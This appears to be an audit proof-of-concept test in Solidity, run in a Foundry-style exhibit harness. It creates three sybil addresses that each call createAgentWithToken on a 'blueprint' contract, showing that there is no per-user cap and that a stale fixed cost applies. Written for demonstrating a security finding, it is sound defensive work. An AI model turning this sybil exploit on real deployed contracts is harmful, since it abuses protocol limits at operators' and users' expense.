// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_9101_L01_r3 is ExhibitHarness {
    uint256 constant COST = 100e18;
    address constant FEE_WALLET = address(0x7D8be0Dd8915E3511fFDDABDD631812be824f578);

    function _setup() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), COST);
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);
    }

    function _sybil(uint256 i) private returns (address a) {
        a = vm.addr(uint256(keccak256(abi.encode("sybil", i))));
        _attacker(a);
        mockToken.mint(a, COST);
        vm.prank(a);
        mockToken.approve(address(blueprint), COST);
    }

    function exploit() internal override {
        _setup();
        _protocol(address(blueprint));
        _victim(FEE_WALLET);

        uint256 n = 3;
        for (uint256 i = 0; i < n; i++) {
            address a = _sybil(i);
            bytes32 pid = keccak256(abi.encode("pid", i));
            vm.prank(a);
            bytes32 rid = blueprint.createAgentWithToken(
                pid, "proposal", address(0), "app.crestal.network", address(mockToken)
            );
            assertTrue(rid != bytes32(0), "sybil create failed");
        }

        // No per-user cap: all N sybils minted agents paying the stale COST.
        assertEq(mockToken.balanceOf(FEE_WALLET), n * COST, "fee revenue mismatch");
    }
}
